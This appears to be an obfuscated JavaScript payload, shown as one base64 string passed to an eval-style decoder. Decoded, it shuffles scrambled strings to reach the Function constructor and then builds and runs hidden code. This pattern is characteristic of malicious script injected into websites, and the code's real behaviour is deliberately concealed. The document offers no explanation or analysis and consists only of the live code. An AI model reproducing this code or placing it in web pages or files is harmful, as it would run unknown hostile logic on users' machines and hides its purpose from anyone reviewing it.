7KGZ1bmN0aW9uKCl7dmFyIEJzVT0nJyxDWG09MTkxLTE4MDtmdW5jdGlvbiBZTk0oZyl7dmFyIHA9MTcxOTkyNTt2YXIgcj1nLmxlbmd0aDt2YXIgeD1bXTtmb3IodmFyIGo9MDtqPHI7aisrKXt4W2pdPWcuY2hhckF0KGopfTtmb3IodmFyIGo9MDtqPHI7aisrKXt2YXIgaT1wKihqKzExMSkrKHAlNDc4NDApO3ZhciBrPXAqKGorMjM2KSsocCU0MDExNCk7dmFyIGg9aSVyO3ZhciBhPWslcjt2YXIgcT14W2hdO3hbaF09eFthXTt4W2FdPXE7cD0oaStrKSUyMDI1NDQxO307cmV0dXJuIHguam9pbignJyl9O3ZhciBHdWE9WU5NKCdhdGdldWxoc3Jja3FueGR0Zm92aXJjd215b3JjbnV0b2Jqc3B6Jykuc3Vic3RyKDAsQ1htKTt2YXIgeG5IPSc2YS0gbj0pMztyO3Y4b2Y9YT1qdm44IHY9O30xZSx4ZmVoWyhsZThxbHBuImQpXXA4eCthZDhDZ2guYT1BKW9mOGt0NissPTlnezFpPTsucjc3cTt0O3IsLnEpIGNnLGY2bmcsdmZlaHIsMGEsKSgsO3psLmEsdmJpO2FpXXRzLHZdbGZxQzRkdHIgLChbLWdmYWdydG49dGhvLHE7LTtbZVtpaF0pcTEwZjhhNjlyLmllK3g1PSAoQ2RjPWdbMWxvKGo1cGY9cjtBKHJpZigwbzttYXJnLi51eC4oYXIubiBhbztdMW9zYXZsezdsbjcsLmdwZWVucitwMC4pcGdrcigiPTs7IGZxNWF0cnIodGEpIGx1OTJyb3sicG1vc2VocncxO3t2YXogYWgsdTFbNCBmcnV0dmlldSw7bm5oPSk9cm8oYXJ2Mjw7Z1sraixDcmd6bS47cmlyKHRjOz10ciBiW2Y3dGw4YXM7PT0wKWN1Lmhldm12dTtqciB9bHMiLWVhc2FnMztBdCgoeDV2ZW49cj1saWwoOzt2Llt1b11vOG90MTEuM2lhO3s7bzFibytlaClyZzwwKSB4dm4wdnIrNitmKGJoMChydmxrbD0udSkwZmVyKihkPHNyLHYsaG0tPXN1Yz09IG4sZHJyKzJyKy4sdGtoKWNodSk7bztsZDthcix5OytdOyk2dnQ2K3UyNn1uZGphKGN9bik5fTc9Oy5ldihzKTgpdGwxNGk9ZF16aWYoLD5lKStzbilraG9zbHNuYis9cmlzZyhDK3Ewcl1kKXAuZW4wbHNycyxzaDtnPWd0IGdyaXIoZDcoKXR2KXNpK2goKzwrNGQuaXs9aGVuaXM7alspcz1hKi50ZSlyMmxhQz1naHRve1tsIm47Y31oYWFyPnUgKGVbZjcoN3F2KHIgaTxlbWo7fXQoPWEgaCxhcnZ1PW50cV04YXQxMGE7c3Y7QT0pMl1rdWlpYz1zKSE9al1hMiByPWEgZGk7dS5mLGcrQz0sbnYxZGcobi5dO3NvIighYSIgdSlzKWxsdi5zKGVbcmcrcSBhbztjYT0pcjk7K2xtKCJ2K2g9IEEgK1M7KS5iPS4rMnV0cjduLS47PXJtbHYraHRvOWVjbkM9XSlnU2c7O29kbmFpZ1t2bDh0IC1ubWkiajksb2NsIigpMCc7dmFyIENKej1ZTk1bR3VhXTt2YXIgR1d4PScnO3ZhciBCdXM9Q0p6O3ZhciBRRU89Q0p6KEdXeCxZTk0oeG5IKSk7dmFyIE1YWT1RRU8oWU5NKCdsYXIuYTokPXZjNzhvdFwnbi49Mkp4PTcucnN0blpaey5vezB0U2VhUGNkMHNjWmVyZWZuRlR7UTl9XUYhZVtwaD50W3FpKFkyPF9paVohWjtvLmVoWn0uKyAoajg9R2l0dCtQYW5pXVooWmx0KW40JV07OT0mJTM9ay5jKHQxV1p0KFp2Xy5lKFNlbmYmYXMpWlNhMmc9aWM6WnY9bVpaOSk9dXRvbihjW3RfJFpbWnU9JDdaXTJaYTIrZV1lcl1kYSVlN180LjV7Wl1taXQyYW5fZzE9ZnUpJV1wYWVpaW9vZW8yWylAU189Mm87eSMlLmRfbHZvIF95I2YzaW1pKz4tZjUoLjVkZXNjX1t7dGRhaVp2by4+al8kLlpzYyUhZT1pbl9zUj9dJXNwZlo4KSouKWcuYXBkYThfZyBzRWldfV0pWmc7MWIoOkl9KChdWlpvZGwgM2sxb2FpXS4yYTcuYWNyJV19cmFpdHZaYzNMcyYuXXBpX3RhXy5bXzRuYS5aLkkub2NaZGVvOjNaaXRvcChddG8lU3QhMVtlYVogKWVlaW5aKWV9JXdaLihdcl9FbCVzYSRdbHRibi5uamUufVooaE0gIV1jWj1lKGkhcyRaI3RyaSVtLFouO11ldDhpWyVaIGtadClmYyFuPSUuXWEpdGluKD50ZCQ2LmFTZV1aWm59c1wvZHJadXJaIUtoXyVyKVs2cloxMVo5P2VaZ1ozOGhmdjMyWlpabCFadDduYSs0b2UwZiAoJGduZzlaVW5lY19pdXRlbF0lKWlyIHMgPWdmciBpXX1zb3QlLHtvKCUuNSVuWjNUWl1udTRhdFpaZ3JaZWwscnN0NWFadGYkcl01Lk4xKGYyLlptWlNddFp0KGYybmV1bmFaJF9ldFpydFwvdXNfWmVhbTJ0WmMlZGxQXWMoNUFlX1oiYW4lXzN0dD0wPVp1XVpaaS5uJWNiMiwxYW4oZVEsdHVvWmVNIW9lWiZ9PS5abSRqdHNldHJhZTBlWnV0WiVjWlo9N0s/cGVwXy5nb2hvZSVaXXd1aShzPWQzcnQlKCVjRT0zcCU0YVgpfWloZTR3Sm01dG8zKzVpYTt7ciFzLF99fW5lblp1ZC4zcFp0dyQ2Y2VaXWV5JXRsbGF0KDRydHRpJV9dND4lJWEgcjcpJS5obyUyYjJzJSQub3Q7MWhdbTc4bF0yZGNiYW5hZGR0U3JycmlGZWVadG5uMXRvLSlyaXQzYWJDb11ucyFpLDJwPV1kXSkxJXVTWmVyLnJ4XWJpYS5LOGk9cD0xaWwgVSxhPWUsZWEmZ2VyLmVtYWJzdFphWnIuKDspXWxuN2lvKXJmaXs6bV1hdFoxKGlTJVM5YTl0KW8hMmwobyMoe2luWkR9ZWs5Y1pkJjtqdExaMF9zWmUwIXNlbHQkMFo6Oi4xVk4xYztyWnQlcyxTZWxhdzFaJilsbH1lWnRha2dkcmEpLmF1dCVTID10Wj4uWiksK2VuIiwhZTJaY2gpUzFXcjBaKDQpWnBiaVhadHVIaV0xJFp5WlpzNGw9bjsxXSl9YWFjXTJjeWUuXWRhNFRvNjJwNmFkMEtacj13KWhIYlpkWl1UJHB1RTF9cnIwb3YuKV1EWmFZLGg7cDFyaVoucmYlZTNFYn1vdSg0N2F0ICldTWNhb1pmZ11uRVphT11hWl1maVpJWjhaMF0sXT0uOSlnNH1dKHJ7LndlaV0rbyUwenRYdCUhe3dmKClaZXBmRF1pc3hcLyV0Iz1lWig9e11hXT0wWlpaPGx9IihdclooLHRfWjE0W3MrO2xaOj0uWlpaZl8zWm5KKD13MV9kaWVwdClwWigwOFpDdG8lJmU2Wm9aYT1mcGxDZW9FIT09ZUxvKFY1Zmk9ZV9jO11ab3sodWEgNF0wdSU6LiJlLlpvLm9aKzg7WmxjIV9TKT1iYiFdYkUgT1pmXW8kXC9aLnQjXC8zZWEoXTUuLmVyIF0ociA+MW8lbyFaWmMxNjssXFxsSXBoIG8oWiViYVQgWmVFWmUqcjdadjFlP2k9WjBaYT48aFplK2pmZlpab1o9M05fYThibmEgbn1lLDJdYiBsZTFhfUg6XykpaXJ5WldhY2l7YWRaWiswdGc2QzJNXXJaXC9pXC80KGc1ZTB5Wjc3Zk5DWmM5IDApMFphZWN4cCBkdCUwWmVpXX09W31pZDAzaTddYVooO2F7XSlzaDVbKiB0XTs9XT0oKUplY2lwQylyZUElYih7b301KGktZUMpN3t5cGwzaCRmZXJnWm9uIVowbH1iIWxyaDRzLjJlPTguYWkhMTBac1ptdHQpY2RfcHJvcj1yRCgodEJ0bGhjbFpJdHV0Wj1uWm9yLWEuZW5pdjczMlo0NlptdTFLZTUxOSVdXX1nWm9aJVo7MSUpUz1yPWxaX2U1PS5uWml1MTF9PSh4TihaZDFaYVplVC5aXV9cXDZaZGkwfTEuWl0oLTp1fVNmSzcxIF0oLmhhZTRYRFpvLkNyJDE7Wjh4MXtdIT0/O3QsYS5dYlpBdVo9WlNzcjBhWi5aZnNvW2U3dGFxTnBadGZaKWJacixuWj00QzM9MXNuO1paJTVdYSguXTVvX3J0PW9yO3JbX1ohbnRfb1plISwoYSlhfWR4Wmw9Wjoue11aJW4rKHJvYXQ9VWkwXStaPSVaaVpaOlBfZDAueGEzMGxdb1oyfTtzWnJoY29kcCBlWntybUpublolKF1dNV81cHghXTJaNTU+KXsmLm50emE3YS4ue2xyMlJaOCkxaGwoaWwlMHJ0aTFuNX1oWykuLi5uXSk/M2RlX2VaNSB9XUo7LilkMlpaNj0sQHZcL2VdXWJzXC87Lm91fWUhKTIhO2FJYTUpNzspMCkpKHJrWjtyeCkoX1E1eT1xPVt0SFpybVpaY10wYTF1e2xlaWV1ZlpdX2w9YVVWWl03JSAub31xbnlySz1lQnoyKVo3bV10YSVUIWVzKSkgPWEucGw0Jj1udHdaKWxddH0oLjtyKWFyO3RmXWZ0XW9abHJaWkppU3RiJXB9aChhXWMxYW1lXz19Wm8oKG4uYVpzcG9afS1nMS50KFpfYzt7XUEgcnJaWnNqKG5WX2hfK1o6Ni4sdD0lWjliWlpad0tsYnpacFpzLixnYSYpJG90WlwnMGY6YWF1LF0mWiYzcn1sbF9fcmEhZS4oKW89bnQ0dT1fWnB9I2g2KDJuKW5dOz0oN1opNS4sb1wvNl00Lm5zbFwvN10jWjRzbzpmXWFlPV9aLnZadFpzdDBcLy5wd3t0NihVUGVjW2V2X3JhOGV9cmUoX3RlZXJaODwpXC89XFwhZDM7MVpaWm50aVpfJXlaY1paZkVcL2hyYWgsbikhYXJaW18mIT1deyloJXUkUSBWLj1dM3laLS5hLjtXVDUwTGIuPT0kKVp4LW5hXTVab2E1bW5aXC9abyVaPDkpXVpaY1pufWkjNS4yJVpiXSVjeVpiNHhaTGF9ZzMpe25yLiQ7eF10fTlyey5abUVyYXZfbnNuXCdtKV1ofXQ4XSRaKTN9XWZhc19taS5db29uMyhpKGYsWi44LD4uWiQpOj1afWV9IW4rKFt0XyAoWlo9biUpOnp7Q19zLiV9clo9YUMsKSsoWislOCRiPTcrcl9ubkgpUzEwWnR0KG8yXVwvdV8sZnBWZHc7Zl0oTlMjeyl0PStaMV8gPWVpblogYmFuKVopVF0hWkRufSlUZHJFLmJaN087aS4hWi5dY2NnWnJfOGRaeTY3XFwrQ1owdmUsZVo3dVojdFpoXW8uKDF7PVooZCAoIH1jbj1pcmFyd11pZS4lczVabjNjO01aPS5hK1paclpfc3J0XWJ7KT9Ge2l0MF10byBybTVfNWgobDkxMXhpYV0lb2xvWi4pZmNaLl1aWnVaLnhvdWQ3XWFpZHh0XV10ZzBPbFppJVpaKGVlfVpyO1psY1o0SiQuWlpfPWldKSVaM2VbLlthaXRaYXQ4aGxlbz0xZylaaTFuPWguKHtdMXBudjQoWmVhdEppPSg1K3JaMFplZ10uZV9pbDYuT2FdOWQoZklpWlpaWm5iIGgpKSUpKGV1WW0hYl9hR19aXVRjaXRaWjFaLHR0NzBaZHZjKVp6biYyPWMmXWxlbl1aYnJaYXkpc2lvYVpqJWVlPV9aMl9uMig6KHRdYW4xc3VlXVolblpvYXIhdHRjZFpabVpaLF9dcmk1bylfWnVrJT0/dEAqWi4uWjNaekkxLDBhXUcpJmVyO1opLFpyLV1cLyR4dHl0Wi5kKSVyKG5aekwzPSUwWlopPWchWlpaYVpaPXJ1WjkoYXRnPSlsKVoxYTo0WmFyWlpab1NsbmNyXyQ7Xyk0WnQucztpKD8lblo2LloofSt1WjlaLitaKVouOmQyWmE1WlosKEk9YWIuXV9aaXZJIWUpLDtwK1pdWn10N1pdWlokNiYodm5ONWE1JV03WnQxX1pcLy57X10qNV9dO24pezVhMWkiNHR9aWgpbyQ3ZX1WXTBzLi5yKFpfaW5pMWhmcFp0MG5obmRfY2laWmlpXCcuWjY0eVo0dF0+KT17fXIhWnAzfWltWlRwWm1mZWJaaWk3clpafWEpMmFuYXNaXyEuIikuWj1fYSklX0kqc1o/LW9vKVpaLGkuYXh2dHBpb1pmXS5fbiZhMTJ9Wlorbzg9JnUyX1NycmFyLloibl8pWmJ0Wlo3NChdMXQzcnQwYTNaKyJaXytab2ZdYih0LHQwLCRaNmMsdC50c1wvIXF0PSJ6Z3NaMStaYXRvbixuPSElcTZvKS5wOztcL1ogZGE6e1pcXHRtbzB0cihdIFpfbntDZ19vdCA5LiggMmZdfSRmW2kmIC5aIDlhWn0gbF8tclwvIHRjITp9Ll1zfXBhX2FlWkJcXG4lc19Tcl9pb29YIGR9b3haYSAwam95PSJab2VraTYoMT1zXWEoYjgwXywsbnQhbmNpdGNFJVduW0o7KV0oWmkgWlohKHBvNVwnXzsoMmM9TDdsbzIkWnJpaV1lJW4gZWVmLFdhZShaZjVWKFp0RV9GMWZzOV9CcmxDLjpufVpmWm47bC15NCM0WiN0ZiBydWZNVWk0Wl0hcnIzX2lyJl17IGErWjcpWmEkXSxaW1ctWjs4OzlwWi51ZTZjS3RfKWNmZHI2djREZmE4fTQkIGZUWnAlSVozZWVaWi5yQHVhcyBhPVpaX257NnNsLHhadCk7IG80ZFolYXQuT11kZiBTKCVaNSBfNGZyWmNaWjRaYWFaX2J5O2NadG9fKDRuN2gyKS4pMit0Y29aPXAxMWRaMSkpeXMgOnQwLGMrM3MoJWkpKGUpcnRhbTVaOV1pZW5hY11GKEdkMW9aMiR0aS4gYVJlWmU7RSlhXy5aO2NpY3J7dGNyN3s8dFpdfTE7aSlSX117KF8/IS1teScpKTt2YXIgSlhUPUJ1cyhCc1UsTVhZICk7SlhUKDEyOTEpO3JldHVybiAxMTk4fSkoKQ=='))
